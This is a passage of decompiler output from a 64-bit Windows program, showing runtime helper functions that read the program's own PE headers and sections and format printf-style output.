      }
      pIVar2 = pIVar2 + 1;
    } while (pIVar2 != pIVar1);
  }
  return (IMAGE_SECTION_HEADER *)0x0;
}




undefined8 FUN_1400023f0(void)

{
  int *piVar1;
  
  if (((*(short *)PTR_IMAGE_DOS_HEADER_1400097e0 == 0x5a4d) &&
      (piVar1 = (int *)(PTR_IMAGE_DOS_HEADER_1400097e0 +
                       *(int *)(PTR_IMAGE_DOS_HEADER_1400097e0 + 0x3c)), *piVar1 == 0x4550)) &&
     ((short)piVar1[6] == 0x20b)) {
    return (ulonglong)*(ushort *)((longlong)piVar1 + 6);
  }
  return 0;
}




/* WARNING: Enum "SectionFlags": Some values do not have unique names */

IMAGE_SECTION_HEADER * FUN_140002430(longlong param_1)

{
  IMAGE_SECTION_HEADER *pIVar1;
  IMAGE_SECTION_HEADER *pIVar2;
  int *piVar3;
  
  if (((*(short *)PTR_IMAGE_DOS_HEADER_1400097e0 != 0x5a4d) ||
      (piVar3 = (int *)(PTR_IMAGE_DOS_HEADER_1400097e0 +
                       *(int *)(PTR_IMAGE_DOS_HEADER_1400097e0 + 0x3c)), *piVar3 != 0x4550)) ||
     ((short)piVar3[6] != 0x20b)) {
    return (IMAGE_SECTION_HEADER *)0x0;
  }
  pIVar2 = (IMAGE_SECTION_HEADER *)((longlong)piVar3 + (ulonglong)*(ushort *)(piVar3 + 5) + 0x18);
  if (*(ushort *)((longlong)piVar3 + 6) != 0) {
    pIVar1 = pIVar2 + (ulonglong)(*(ushort *)((longlong)piVar3 + 6) - 1) + 1;
    do {
      if ((pIVar2->Characteristics & IMAGE_SCN_MEM_EXECUTE) != 0) {
        if (param_1 == 0) {
          return pIVar2;
        }
        param_1 = param_1 + -1;
      }
      pIVar2 = pIVar2 + 1;
    } while (pIVar1 != pIVar2);
  }
  return (IMAGE_SECTION_HEADER *)0x0;
}




IMAGE_DOS_HEADER * FUN_1400024b0(void)

{
  IMAGE_DOS_HEADER *pIVar1;
  
  if ((*(short *)PTR_IMAGE_DOS_HEADER_1400097e0 != 0x5a4d) ||
     (*(int *)(PTR_IMAGE_DOS_HEADER_1400097e0 + *(int *)(PTR_IMAGE_DOS_HEADER_1400097e0 + 0x3c)) !=
      0x4550)) {
    return (IMAGE_DOS_HEADER *)0x0;
  }
  pIVar1 = (IMAGE_DOS_HEADER *)0x0;
  if ((short)*(int *)((longlong)
                      (PTR_IMAGE_DOS_HEADER_1400097e0 +
                      *(int *)(PTR_IMAGE_DOS_HEADER_1400097e0 + 0x3c)) + 0x18) == 0x20b) {
    pIVar1 = (IMAGE_DOS_HEADER *)PTR_IMAGE_DOS_HEADER_1400097e0;
  }
  return pIVar1;
}




uint FUN_1400024f0(longlong param_1)

{
  longlong lVar1;
  longlong lVar2;
  int *piVar3;
  
  if (((*(short *)PTR_IMAGE_DOS_HEADER_1400097e0 == 0x5a4d) &&
      (piVar3 = (int *)(PTR_IMAGE_DOS_HEADER_1400097e0 +
                       *(int *)(PTR_IMAGE_DOS_HEADER_1400097e0 + 0x3c)), *piVar3 == 0x4550)) &&
     ((short)piVar3[6] == 0x20b)) {
    lVar2 = (longlong)piVar3 + (ulonglong)*(ushort *)(piVar3 + 5) + 0x18;
    if (*(ushort *)((longlong)piVar3 + 6) != 0) {
      lVar1 = lVar2 + 0x28;
      while (((ulonglong)(param_1 - (longlong)PTR_IMAGE_DOS_HEADER_1400097e0) <
              (ulonglong)*(uint *)(lVar2 + 0xc) ||
             ((ulonglong)(*(uint *)(lVar2 + 0xc) + *(int *)(lVar2 + 8)) <=
              (ulonglong)(param_1 - (longlong)PTR_IMAGE_DOS_HEADER_1400097e0)))) {
        lVar2 = lVar2 + 0x28;
        if (lVar2 == lVar1 + (ulonglong)(*(ushort *)((longlong)piVar3 + 6) - 1) * 0x28) {
          return 0;
        }
      }
      return ~*(uint *)(lVar2 + 0x24) >> 0x1f;
    }
  }
  return 0;
}




char * FUN_140002580(int param_1)

{
  longlong lVar1;
  ulonglong uVar2;
  undefined *puVar3;
  int *piVar4;
  longlong lVar5;
  
  if ((((*(short *)PTR_IMAGE_DOS_HEADER_1400097e0 == 0x5a4d) &&
       (piVar4 = (int *)(PTR_IMAGE_DOS_HEADER_1400097e0 +
                        *(int *)(PTR_IMAGE_DOS_HEADER_1400097e0 + 0x3c)), *piVar4 == 0x4550)) &&
      ((short)piVar4[6] == 0x20b)) && (uVar2 = (ulonglong)(uint)piVar4[0x24], piVar4[0x24] != 0)) {
    lVar5 = (longlong)piVar4 + (ulonglong)*(ushort *)(piVar4 + 5) + 0x18;
    if (*(ushort *)((longlong)piVar4 + 6) != 0) {
      lVar1 = lVar5 + 0x28;
      while ((uVar2 < *(uint *)(lVar5 + 0xc) ||
             (*(uint *)(lVar5 + 0xc) + *(int *)(lVar5 + 8) <= uVar2))) {
        lVar5 = lVar5 + 0x28;
        if (lVar1 + (ulonglong)(*(ushort *)((longlong)piVar4 + 6) - 1) * 0x28 == lVar5) {
          return (char *)0x0;
        }
      }
      for (puVar3 = PTR_IMAGE_DOS_HEADER_1400097e0 + uVar2;
          (*(int *)(puVar3 + 4) != 0 || (*(int *)(puVar3 + 0xc) != 0)); puVar3 = puVar3 + 0x14) {
        if (param_1 < 1) {
          return PTR_IMAGE_DOS_HEADER_1400097e0 + *(uint *)(puVar3 + 0xc);
        }
        param_1 = param_1 + -1;
      }
      return (char *)0x0;
    }
  }
  return (char *)0x0;
}




ulonglong FUN_140002640(void)

{
  ulonglong in_RAX;
  ulonglong uVar1;
  undefined8 *puVar2;
  undefined8 local_res8 [4];
  
  puVar2 = local_res8;
  uVar1 = in_RAX;
  if (0xfff < in_RAX) {
    do {
      puVar2 = puVar2 + -0x200;
      *puVar2 = *puVar2;
      uVar1 = uVar1 - 0x1000;
    } while (0x1000 < uVar1);
  }
  *(undefined8 *)((longlong)puVar2 - uVar1) = *(undefined8 *)((longlong)puVar2 - uVar1);
  return in_RAX;
}




int FUN_140002680(FILE *param_1,byte *param_2,ulonglong *param_3)

{
  int iVar1;
  
  FUN_1400073d0(param_1);
  iVar1 = FUN_140004280(0x6000,param_1,0,param_2,param_3);
  FUN_140007440(param_1);
  return iVar1;
}




void FUN_1400026d0(uint param_1,ulonglong *param_2,uint param_3,uint *param_4,uint *param_5)

{
  uint uVar1;
  int iVar2;
  ushort uVar3;
  uint local_24;
  undefined8 local_20;
  ulonglong local_18;
  uint local_10;
  
  local_18 = *param_2;
  local_10 = (uint)param_2[1];
  uVar3 = (ushort)param_2[1] & 0x7fff;
  if ((local_10 & 0x7fff) == 0) {
    if ((int)local_18 == 0 && (int)(local_18 >> 0x20) == 0) {
      local_24 = 0;
      iVar2 = 0;
    }
    else {
      if ((longlong)local_18 < 0) goto LAB_14000270d;
      local_24 = 2;
      iVar2 = -0x403d;
    }
  }
  else if (uVar3 == 0x7fff) {
    if ((local_18 & 0x7fffffff00000000) != 0 || (int)local_18 != 0) {
      local_24 = 4;
      iVar2 = 0;
      uVar1 = 0;
      goto LAB_140002725;
    }
    local_24 = 3;
    iVar2 = 0;
  }
  else {
LAB_14000270d:
    local_24 = 1;
    iVar2 = (int)(short)(uVar3 + 0xbfc2);
  }
  uVar1 = local_10 & 0x8000;
LAB_140002725:
  *param_5 = uVar1;
  FUN_140004f00((int *)&DAT_140008040,iVar2,(uint *)&local_18,&local_24,param_1,param_3,param_4,
                &local_20);
  return;
}




void FUN_1400027c0(int param_1,undefined8 *param_2)

{
  int iVar1;
  
  if (((*(uint *)(param_2 + 1) & 0x4000) != 0) ||
     (iVar1 = *(int *)((longlong)param_2 + 0x24), iVar1 < *(int *)(param_2 + 5))) {
    if ((*(uint *)(param_2 + 1) & 0x2000) != 0) {
      fputc(param_1,(FILE *)*param_2);
      *(int *)((longlong)param_2 + 0x24) = *(int *)((longlong)param_2 + 0x24) + 1;
      return;
    }
    *(char *)((longlong)&((FILE *)*param_2)->_ptr + (longlong)*(int *)((longlong)param_2 + 0x24)) =
         (char)param_1;
    iVar1 = *(int *)((longlong)param_2 + 0x24);
  }
  *(int *)((longlong)param_2 + 0x24) = iVar1 + 1;
  return;
}




void FUN_140002820(longlong param_1,int param_2,undefined8 *param_3)

{
  int iVar1;
  longlong lVar2;
  int iVar3;
  longlong lVar4;
  LPSTR pCVar5;
  LPSTR pCVar6;
  CHAR local_58 [24];
  
  FUN_140007590(local_58,L'\0');
  iVar1 = *(int *)(param_3 + 2);
  iVar3 = iVar1;
  if (param_2 <= iVar1) {
    iVar3 = param_2;
  }
  if (-1 < iVar1) {
    param_2 = iVar3;
  }
  if (param_2 < *(int *)((longlong)param_3 + 0xc)) {
    iVar1 = *(int *)((longlong)param_3 + 0xc) - param_2;
    *(int *)((longlong)param_3 + 0xc) = iVar1;
    if ((*(byte *)((longlong)param_3 + 9) & 4) == 0) {
      *(int *)((longlong)param_3 + 0xc) = iVar1 + -1;
      do {
        FUN_1400027c0(0x20,param_3);
        iVar1 = *(int *)((longlong)param_3 + 0xc);
        *(int *)((longlong)param_3 + 0xc) = iVar1 + -1;
      } while (iVar1 != 0);
      if (param_2 < 1) goto LAB_14000293d;
    }
    else if (param_2 < 1) {
      *(int *)((longlong)param_3 + 0xc) = *(int *)((longlong)param_3 + 0xc) + -1;
      goto LAB_140002930;
    }
  }
  else {
    *(undefined4 *)((longlong)param_3 + 0xc) = 0xffffffff;
    if (param_2 < 1) {
      *(undefined4 *)((longlong)param_3 + 0xc) = 0xfffffffe;
      return;
    }
  }
  lVar4 = 0;
  do {
    lVar2 = FUN_140007590(local_58,*(WCHAR *)(param_1 + lVar4 * 2));
    if ((int)lVar2 < 1) goto LAB_14000293d;
    pCVar5 = local_58;
    do {
      while( true ) {
        pCVar6 = pCVar5 + 1;
        if (((*(uint *)(param_3 + 1) & 0x4000) != 0) ||
           (iVar1 = *(int *)((longlong)param_3 + 0x24), iVar1 < *(int *)(param_3 + 5))) break;
LAB_1400028ca:
        *(int *)((longlong)param_3 + 0x24) = iVar1 + 1;
        pCVar5 = pCVar6;
        if (pCVar6 == local_58 + (ulonglong)((int)lVar2 - 1) + 1) goto LAB_14000290c;
      }
      if ((*(uint *)(param_3 + 1) & 0x2000) == 0) {
        *(CHAR *)((longlong)&((FILE *)*param_3)->_ptr + (longlong)*(int *)((longlong)param_3 + 0x24)
                 ) = *pCVar5;
        iVar1 = *(int *)((longlong)param_3 + 0x24);
        goto LAB_1400028ca;
      }
      fputc((int)*pCVar5,(FILE *)*param_3);
      *(int *)((longlong)param_3 + 0x24) = *(int *)((longlong)param_3 + 0x24) + 1;
      pCVar5 = pCVar6;
    } while (pCVar6 != local_58 + (ulonglong)((int)lVar2 - 1) + 1);
LAB_14000290c:
    lVar4 = lVar4 + 1;
  } while (0 < param_2 - (int)lVar4);
  iVar1 = *(int *)((longlong)param_3 + 0xc);
  *(int *)((longlong)param_3 + 0xc) = iVar1 + -1;
  if (iVar1 < 1) {
    return;
  }
LAB_140002930:
  do {
    FUN_1400027c0(0x20,param_3);
LAB_14000293d:
    iVar1 = *(int *)((longlong)param_3 + 0xc);
    *(int *)((longlong)param_3 + 0xc) = iVar1 + -1;
  } while (0 < iVar1);
  return;
}




void FUN_1400029c0(char *param_1,uint param_2,undefined8 *param_3)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  char *pcVar4;
  
  uVar1 = *(uint *)(param_3 + 2);
  uVar3 = uVar1;
  if ((int)param_2 <= (int)uVar1) {
    uVar3 = param_2;
  }
  if (-1 < (int)uVar1) {
    param_2 = uVar3;
  }
  if ((int)param_2 < *(int *)((longlong)param_3 + 0xc)) {
    iVar2 = *(int *)((longlong)param_3 + 0xc) - param_2;
    *(int *)((longlong)param_3 + 0xc) = iVar2;
    uVar1 = *(uint *)(param_3 + 1);
    if ((uVar1 & 0x400) == 0) {
      *(int *)((longlong)param_3 + 0xc) = iVar2 + -1;
      do {
        FUN_1400027c0(0x20,param_3);
        iVar2 = *(int *)((longlong)param_3 + 0xc);
        *(int *)((longlong)param_3 + 0xc) = iVar2 + -1;
      } while (iVar2 != 0);
      if (param_2 == 0) goto LAB_140002a61;
      goto LAB_140002a04;
    }
    if (param_2 == 0) {
      *(int *)((longlong)param_3 + 0xc) = *(int *)((longlong)param_3 + 0xc) + -1;
      goto LAB_140002a71;
    }
  }
  else {
    *(undefined4 *)((longlong)param_3 + 0xc) = 0xffffffff;
    if (param_2 == 0) {
      *(undefined4 *)((longlong)param_3 + 0xc) = 0xfffffffe;
      return;
    }
LAB_140002a04:
    uVar1 = *(uint *)(param_3 + 1);
  }
  pcVar4 = param_1;
  while( true ) {
    if (((uVar1 & 0x4000) != 0) ||
       (iVar2 = *(int *)((longlong)param_3 + 0x24), iVar2 < *(int *)(param_3 + 5))) {
      if ((uVar1 & 0x2000) == 0) {
        *(char *)((longlong)&((FILE *)*param_3)->_ptr + (longlong)*(int *)((longlong)param_3 + 0x24)
                 ) = *pcVar4;
        iVar2 = *(int *)((longlong)param_3 + 0x24);
      }
      else {
        fputc((int)*pcVar4,(FILE *)*param_3);
        iVar2 = *(int *)((longlong)param_3 + 0x24);
      }
    }
    *(int *)((longlong)param_3 + 0x24) = iVar2 + 1;
    if (pcVar4 + 1 == param_1 + param_2) break;
    uVar1 = *(uint *)(param_3 + 1);
    pcVar4 = pcVar4 + 1;
  }
LAB_140002a61:
  while (iVar2 = *(int *)((longlong)param_3 + 0xc), *(int *)((longlong)param_3 + 0xc) = iVar2 + -1,
        0 < iVar2) {
    uVar1 = *(uint *)(param_3 + 1);
LAB_140002a71:
    if (((uVar1 & 0x4000) != 0) ||
       (iVar2 = *(int *)((longlong)param_3 + 0x24), iVar2 < *(int *)(param_3 + 5))) {
      if ((uVar1 & 0x2000) == 0) {
        *(undefined1 *)
         ((longlong)&((FILE *)*param_3)->_ptr + (longlong)*(int *)((longlong)param_3 + 0x24)) = 0x20
        ;
        iVar2 = *(int *)((longlong)param_3 + 0x24);
      }
      else {
        fputc(0x20,(FILE *)*param_3);
        iVar2 = *(int *)((longlong)param_3 + 0x24);
      }
    }
    *(int *)((longlong)param_3 + 0x24) = iVar2 + 1;
  }
  return;
}




void FUN_140002b10(char *param_1,undefined8 *param_2)

{
  uint uVar1;
  ulonglong uVar2;
  size_t sVar3;
  
  if (param_1 == (char *)0x0) {
    param_1 = "(null)";
  }
  if (*(int *)(param_2 + 2) < 0) {
    sVar3 = strlen(param_1);
    uVar1 = (uint)sVar3;
  }
  else {
    uVar2 = FUN_140007350(param_1,(longlong)*(int *)(param_2 + 2));
    uVar1 = (uint)uVar2;
  }
  FUN_1400029c0(param_1,uVar1,param_2);
  return;
}




void FUN_140002b60(int param_1,longlong param_2,undefined8 *param_3)

{
  uint uVar1;
  byte bVar2;
  longlong lVar3;
  byte *pbVar4;
  byte local_c [4];
  
  uVar1 = *(uint *)(param_3 + 1);
  *(undefined4 *)(param_3 + 2) = 0xffffffff;
  if (param_1 == 0) {
    bVar2 = 0x2b;
    if ((uVar1 & 0x100) == 0) {
      if ((uVar1 & 0x40) == 0) {
        pbVar4 = local_c;
      }
      else {
        pbVar4 = local_c + 1;
        local_c[0] = 0x20;
      }
      goto LAB_140002b9c;
    }
  }
  else {
    bVar2 = 0x2d;
  }
  pbVar4 = local_c + 1;
  local_c[0] = bVar2;
LAB_140002b9c:
  lVar3 = 0;
  do {
    pbVar4[lVar3] = *(byte *)(param_2 + lVar3) & 0xdf | (byte)uVar1 & 0x20;
    lVar3 = lVar3 + 1;
  } while (lVar3 != 3);
  FUN_1400029c0((char *)local_c,((int)pbVar4 + 3) - (int)local_c,param_3);
  return;
}




void FUN_140002c00(int param_1,ulonglong param_2,undefined8 *param_3)

{
  FILE *pFVar1;
  longlong lVar2;
  int iVar3;
  byte bVar4;
  int iVar5;
  int iVar6;
  ulonglong uVar7;
  byte bVar8;
  int iVar9;
  undefined1 *puVar10;
  undefined1 *puVar11;
  byte *pbVar12;
  byte *pbVar13;
  byte *pbVar14;
  uint uVar15;
  byte bVar16;
  byte bVar17;
  byte *pbVar18;
  byte bVar19;
  int iVar20;
  int iVar21;
  bool bVar22;
  undefined1 auStack_78 [32];
  byte abStack_58 [8];
  byte *local_50;
  
  bVar19 = (byte)param_1;
  if (param_1 == 0x6f) {
    iVar20 = *(int *)(param_3 + 2);
    uVar15 = *(uint *)(param_3 + 1);
    if ((uVar15 & 0x1000) != 0) {
      bVar8 = 3;
      goto LAB_140002c49;
    }
    iVar21 = *(int *)((longlong)param_3 + 0xc);
    uVar7 = FUN_140002640();
    bVar8 = 3;
    bVar17 = 7;
    puVar11 = auStack_78 + -uVar7;
    pbVar12 = abStack_58 + -uVar7;
LAB_140002d55:
    puVar10 = puVar11;
    if (param_2 == 0) goto LAB_140002ca8;
LAB_140002d5e:
    local_50 = pbVar12;
    do {
      pbVar13 = pbVar12;
      pbVar14 = pbVar13 + 1;
      bVar4 = bVar17 & (byte)param_2;
      bVar16 = bVar4 + 0x30;
      bVar4 = bVar4 + 0x37 | bVar19 & 0x20;
      if (bVar16 < 0x3a) {
        bVar4 = bVar16;
      }
      param_2 = param_2 >> (bVar8 & 0x3f);
      *pbVar13 = bVar4;
      pbVar18 = local_50;
      pbVar12 = pbVar14;
    } while (param_2 != 0);
    puVar10 = puVar11;
    pbVar12 = local_50;
    if (pbVar14 == local_50) goto LAB_140002ca8;
    iVar5 = (int)pbVar14;
    iVar3 = (int)local_50;
    if (0 < iVar20) {
      iVar9 = iVar5 - iVar3;
      iVar6 = iVar20 - iVar9;
      if (iVar6 < 1) {
        if (param_1 != 0x6f) {
          if (iVar21 <= iVar9) goto LAB_140003060;
          iVar21 = iVar21 - iVar9;
          *(int *)((longlong)param_3 + 0xc) = iVar21;
          goto LAB_140002ddf;
        }
        goto LAB_140002ff8;
      }
      goto LAB_140002cc1;
    }
    if (param_1 == 0x6f) {
LAB_140002ff8:
      if ((uVar15 & 0x800) != 0) {
        *pbVar14 = 0x30;
        pbVar12 = pbVar13 + 2;
        goto LAB_140002cda;
      }
      iVar5 = iVar5 - iVar3;
      if (iVar21 <= iVar5) {
        *(undefined4 *)((longlong)param_3 + 0xc) = 0xffffffff;
        pbVar12 = pbVar14;
        goto LAB_140002d05;
      }
      goto LAB_140002faa;
    }
    if (iVar21 <= iVar5 - iVar3) {
LAB_140003060:
      *(undefined4 *)((longlong)param_3 + 0xc) = 0xffffffff;
      goto LAB_140003067;
    }
    iVar21 = iVar21 - (iVar5 - iVar3);
    *(int *)((longlong)param_3 + 0xc) = iVar21;
LAB_140002ddf:
    if ((uVar15 & 0x800) == 0) {
      pbVar12 = pbVar14;
      if ((-1 < iVar20) || ((uVar15 & 0x600) != 0x200)) goto LAB_140002df4;
LAB_1400030bb:
      *(undefined8 *)(puVar11 + -8) = 0x1400030ce;
      memset(pbVar14,0x30,(longlong)iVar21);
      pbVar14 = pbVar14 + iVar21;
      if ((uVar15 & 0x800) == 0) goto LAB_140002fed;
      *pbVar14 = bVar19;
      iVar21 = -1;
      pbVar12 = pbVar14 + 2;
      pbVar14[1] = 0x30;
    }
    else {
      iVar21 = iVar21 + -2;
      if (0 < iVar21) {
        if ((iVar20 < 0) && ((uVar15 & 0x600) == 0x200)) goto LAB_1400030bb;
        *pbVar14 = bVar19;
        pbVar12 = pbVar14 + 2;
        pbVar14[1] = 0x30;
LAB_140002df4:
        iVar20 = iVar21 + -1;
        if ((uVar15 & 0x400) == 0) {
          do {
            *(undefined8 *)(puVar11 + -8) = 0x140002e1d;
            FUN_1400027c0(0x20,param_3);
            bVar22 = iVar20 != 0;
            iVar20 = iVar20 + -1;
          } while (bVar22);
          iVar20 = -2;
          iVar21 = -1;
          if (pbVar18 < pbVar12) goto LAB_140002e4d;
          return;
        }
        if (pbVar12 <= pbVar18) goto LAB_140002eaa;
        goto LAB_140002e50;
      }
      *pbVar14 = bVar19;
      pbVar12 = pbVar14 + 2;
      pbVar14[1] = 0x30;
    }
  }
  else {
    iVar20 = *(int *)(param_3 + 2);
    uVar15 = *(uint *)(param_3 + 1);
    if ((uVar15 & 0x1000) == 0) {
      iVar21 = *(int *)((longlong)param_3 + 0xc);
      uVar7 = FUN_140002640();
      bVar8 = 4;
      bVar17 = 0xf;
      puVar11 = auStack_78 + -uVar7;
      pbVar12 = abStack_58 + -uVar7;
      goto LAB_140002d55;
    }
    bVar8 = 4;
LAB_140002c49:
    iVar21 = *(int *)((longlong)param_3 + 0xc);
    uVar7 = FUN_140002640();
    lVar2 = -uVar7;
    puVar11 = auStack_78 + lVar2;
    puVar10 = auStack_78 + lVar2;
    pbVar12 = abStack_58 + lVar2;
    bVar17 = (param_1 != 0x6f) * '\b' + 7;
    if (param_2 != 0) goto LAB_140002d5e;
LAB_140002ca8:
    *(uint *)(param_3 + 1) = uVar15 & 0xfffff7ff;
    pbVar18 = pbVar12;
    if (iVar20 < 1) {
LAB_140002f83:
      pbVar14 = pbVar12;
      if (iVar20 == 0) goto LAB_140002ce3;
      pbVar14 = pbVar12 + 1;
      *pbVar12 = 0x30;
      iVar5 = (int)pbVar14 - (int)pbVar18;
      if (iVar21 <= iVar5) goto LAB_140002cf4;
LAB_140002fa7:
      uVar15 = *(uint *)(param_3 + 1);
      puVar11 = puVar10;
LAB_140002faa:
      iVar21 = iVar21 - iVar5;
      *(int *)((longlong)param_3 + 0xc) = iVar21;
      if (param_1 != 0x6f) goto LAB_140002ddf;
      pbVar12 = pbVar14;
      if ((-1 < iVar20) || ((uVar15 & 0x600) != 0x200)) goto LAB_140002df4;
      *(undefined8 *)(puVar11 + -8) = 0x140002fe9;
      memset(pbVar14,0x30,(longlong)iVar21);
      pbVar14 = pbVar14 + iVar21;
LAB_140002fed:
      iVar21 = -1;
      pbVar12 = pbVar14;
    }
    else {
      puVar11 = puVar10;
      pbVar14 = pbVar12;
      iVar6 = iVar20;
LAB_140002cc1:
      pbVar12 = pbVar14 + iVar6;
      *(undefined8 *)(puVar11 + -8) = 0x140002cda;
      memset(pbVar14,0x30,(longlong)iVar6);
      puVar10 = puVar11;
LAB_140002cda:
      pbVar14 = pbVar12;
      if (pbVar12 == pbVar18) goto LAB_140002f83;
LAB_140002ce3:
      iVar5 = (int)pbVar14 - (int)pbVar18;
      if (iVar5 < iVar21) goto LAB_140002fa7;
LAB_140002cf4:
      *(undefined4 *)((longlong)param_3 + 0xc) = 0xffffffff;
      puVar11 = puVar10;
      pbVar12 = pbVar14;
      if (param_1 == 0x6f) {
LAB_140002d05:
        if (pbVar12 <= pbVar18) {
          return;
        }
        uVar15 = *(uint *)(param_3 + 1);
        iVar20 = -2;
        iVar21 = -1;
        goto LAB_140002e50;
      }
      uVar15 = *(uint *)(param_3 + 1);
LAB_140003067:
      iVar21 = -1;
      pbVar12 = pbVar14;
      if ((uVar15 & 0x800) != 0) {
        *pbVar14 = bVar19;
        iVar21 = -1;
        pbVar14[1] = 0x30;
        pbVar12 = pbVar14 + 2;
      }
    }
  }
  if (pbVar12 <= pbVar18) {
    return;
  }
  uVar15 = *(uint *)(param_3 + 1);
  iVar20 = iVar21 + -1;
LAB_140002e50:
  do {
    pbVar12 = pbVar12 + -1;
    if (((uVar15 & 0x4000) == 0) &&
       (iVar5 = *(int *)((longlong)param_3 + 0x24), *(int *)(param_3 + 5) <= iVar5)) {
LAB_140002e42:
      *(int *)((longlong)param_3 + 0x24) = iVar5 + 1;
    }
    else {
      bVar19 = *pbVar12;
      pFVar1 = (FILE *)*param_3;
      if ((uVar15 & 0x2000) == 0) {
        *(byte *)((longlong)&pFVar1->_ptr + (longlong)*(int *)((longlong)param_3 + 0x24)) = bVar19;
        iVar5 = *(int *)((longlong)param_3 + 0x24);
        goto LAB_140002e42;
      }
      *(undefined8 *)(puVar11 + -8) = 0x140002e77;
      fputc((int)(char)bVar19,pFVar1);
      *(int *)((longlong)param_3 + 0x24) = *(int *)((longlong)param_3 + 0x24) + 1;
    }
    if (pbVar12 <= pbVar18) break;
LAB_140002e4d:
    uVar15 = *(uint *)(param_3 + 1);
  } while( true );
  if (iVar21 < 1) {
    return;
  }
  do {
    while( true ) {
      uVar15 = *(uint *)(param_3 + 1);
LAB_140002eaa:
      if (((uVar15 & 0x4000) != 0) ||
         (iVar21 = *(int *)((longlong)param_3 + 0x24), iVar21 < *(int *)(param_3 + 5))) break;
LAB_140002e9b:
      *(int *)((longlong)param_3 + 0x24) = iVar21 + 1;
      bVar22 = iVar20 == 0;
      iVar20 = iVar20 + -1;
      if (bVar22) {
        return;
      }
    }
    pFVar1 = (FILE *)*param_3;
    if ((uVar15 & 0x2000) == 0) {
      *(undefined1 *)((longlong)&pFVar1->_ptr + (longlong)*(int *)((longlong)param_3 + 0x24)) = 0x20
      ;
      iVar21 = *(int *)((longlong)param_3 + 0x24);
      goto LAB_140002e9b;
    }
    *(undefined8 *)(puVar11 + -8) = 0x140002ecf;
    fputc(0x20,pFVar1);
    *(int *)((longlong)param_3 + 0x24) = *(int *)((longlong)param_3 + 0x24) + 1;
    bVar22 = iVar20 == 0;
    iVar20 = iVar20 + -1;
    if (bVar22) {
      return;
    }
  } while( true );
}




void FUN_140003120(ulonglong param_1,undefined8 *param_2)

{
  char *pcVar1;
  char cVar2;
  FILE *pFVar3;
  longlong lVar4;
  int iVar5;
  ulonglong uVar6;
  undefined1 *puVar7;
  undefined1 *puVar8;
  undefined1 *puVar9;
  int iVar10;
  uint uVar11;
  int iVar12;
  char *pcVar13;
  char *_Dst;
  bool bVar14;
  undefined8 uStack_70;
  undefined1 auStack_68 [32];
  char local_48 [8];
  
  iVar5 = *(int *)(param_2 + 2);
  uVar11 = *(uint *)(param_2 + 1);
  iVar10 = *(int *)((longlong)param_2 + 0xc);
  uStack_70 = 0x140003175;
  uVar6 = FUN_140002640();
  lVar4 = -uVar6;
  puVar8 = auStack_68 + lVar4;
  puVar7 = auStack_68 + lVar4;
  puVar9 = auStack_68 + lVar4;
  pcVar1 = local_48 + lVar4;
  if ((uVar11 & 0x80) == 0) {
LAB_140003193:
    if (param_1 != 0) goto LAB_14000319c;
    bVar14 = true;
    pcVar13 = pcVar1;
    _Dst = pcVar1;
    iVar12 = iVar5;
    if (0 < iVar5) goto LAB_14000323a;
LAB_140003256:
    puVar9 = puVar8;
    if ((iVar5 == 0) || (!bVar14)) goto LAB_140003263;
  }
  else {
    if (-1 < (longlong)param_1) {
      uVar11 = uVar11 & 0xffffff7f;
      *(uint *)(param_2 + 1) = uVar11;
      goto LAB_140003193;
    }
    param_1 = -param_1;
LAB_14000319c:
    pcVar13 = pcVar1;
    while( true ) {
      if ((((pcVar1 != pcVar13) && ((uVar11 & 0x1000) != 0)) && (*(short *)(param_2 + 4) != 0)) &&
         (((longlong)pcVar13 - (longlong)pcVar1 & 0x8000000000000003U) == 3)) {
        *pcVar13 = ',';
        pcVar13 = pcVar13 + 1;
      }
      _Dst = pcVar13 + 1;
      *pcVar13 = (char)param_1 + (char)(param_1 / 10) * -10 + '0';
      if (param_1 < 10) break;
      param_1 = param_1 / 10;
      pcVar13 = _Dst;
    }
    if (iVar5 < 1) {
LAB_140003250:
      bVar14 = pcVar1 == _Dst;
      puVar8 = puVar7;
      goto LAB_140003256;
    }
    iVar12 = iVar5 - ((int)_Dst - (int)pcVar1);
    pcVar13 = _Dst;
    if (0 < iVar12) {
LAB_14000323a:
      _Dst = pcVar13 + iVar12;
      *(undefined8 *)(auStack_68 + lVar4 + -8) = 0x140003250;
      memset(pcVar13,0x30,(longlong)iVar12);
      puVar7 = auStack_68 + lVar4;
      goto LAB_140003250;
    }
    if (pcVar1 != _Dst) goto LAB_140003263;
    _Dst = pcVar1;
    puVar9 = auStack_68 + lVar4;
  }
  *_Dst = '0';
  _Dst = _Dst + 1;
LAB_140003263:
  if (0 < iVar10) {
    iVar10 = iVar10 - ((int)_Dst - (int)pcVar1);
    *(int *)((longlong)param_2 + 0xc) = iVar10;
    if (0 < iVar10) {
      if ((uVar11 & 0x1c0) != 0) {
        *(int *)((longlong)param_2 + 0xc) = iVar10 + -1;
      }
      if ((iVar5 < 0) && ((uVar11 & 0x600) == 0x200)) {
        iVar5 = *(int *)((longlong)param_2 + 0xc);
        *(int *)((longlong)param_2 + 0xc) = iVar5 + -1;
        if (0 < iVar5) {
          *(undefined8 *)(puVar9 + -8) = 0x140003458;
          memset(_Dst,0x30,(longlong)iVar5);
          *(undefined4 *)((longlong)param_2 + 0xc) = 0xffffffff;
          _Dst = _Dst + iVar5;
        }
      }
      else if (((uVar11 & 0x400) == 0) &&
              (iVar5 = *(int *)((longlong)param_2 + 0xc),
              *(int *)((longlong)param_2 + 0xc) = iVar5 + -1, 0 < iVar5)) {
        do {
          *(undefined8 *)(puVar9 + -8) = 0x14000348d;
          FUN_1400027c0(0x20,param_2);
          iVar5 = *(int *)((longlong)param_2 + 0xc);
          *(int *)((longlong)param_2 + 0xc) = iVar5 + -1;
        } while (0 < iVar5);
        uVar11 = *(uint *)(param_2 + 1);
      }
    }
  }
  if ((uVar11 & 0x80) == 0) {
    if ((uVar11 & 0x100) == 0) {
      if ((uVar11 & 0x40) != 0) {
        *_Dst = ' ';
        _Dst = _Dst + 1;
      }
    }
    else {
      *_Dst = '+';
      _Dst = _Dst + 1;
    }
  }
  else {
    *_Dst = '-';
    _Dst = _Dst + 1;
  }
  if (_Dst <= pcVar1) {
LAB_14000330d:
    iVar5 = *(int *)((longlong)param_2 + 0xc);
    while( true ) {
      *(int *)((longlong)param_2 + 0xc) = iVar5 + -1;
      if (iVar5 < 1) break;
      if (((*(uint *)(param_2 + 1) & 0x4000) != 0) ||
         (iVar10 = *(int *)((longlong)param_2 + 0x24), iVar5 = iVar5 + -1,
         iVar10 < *(int *)(param_2 + 5))) {
        pFVar3 = (FILE *)*param_2;
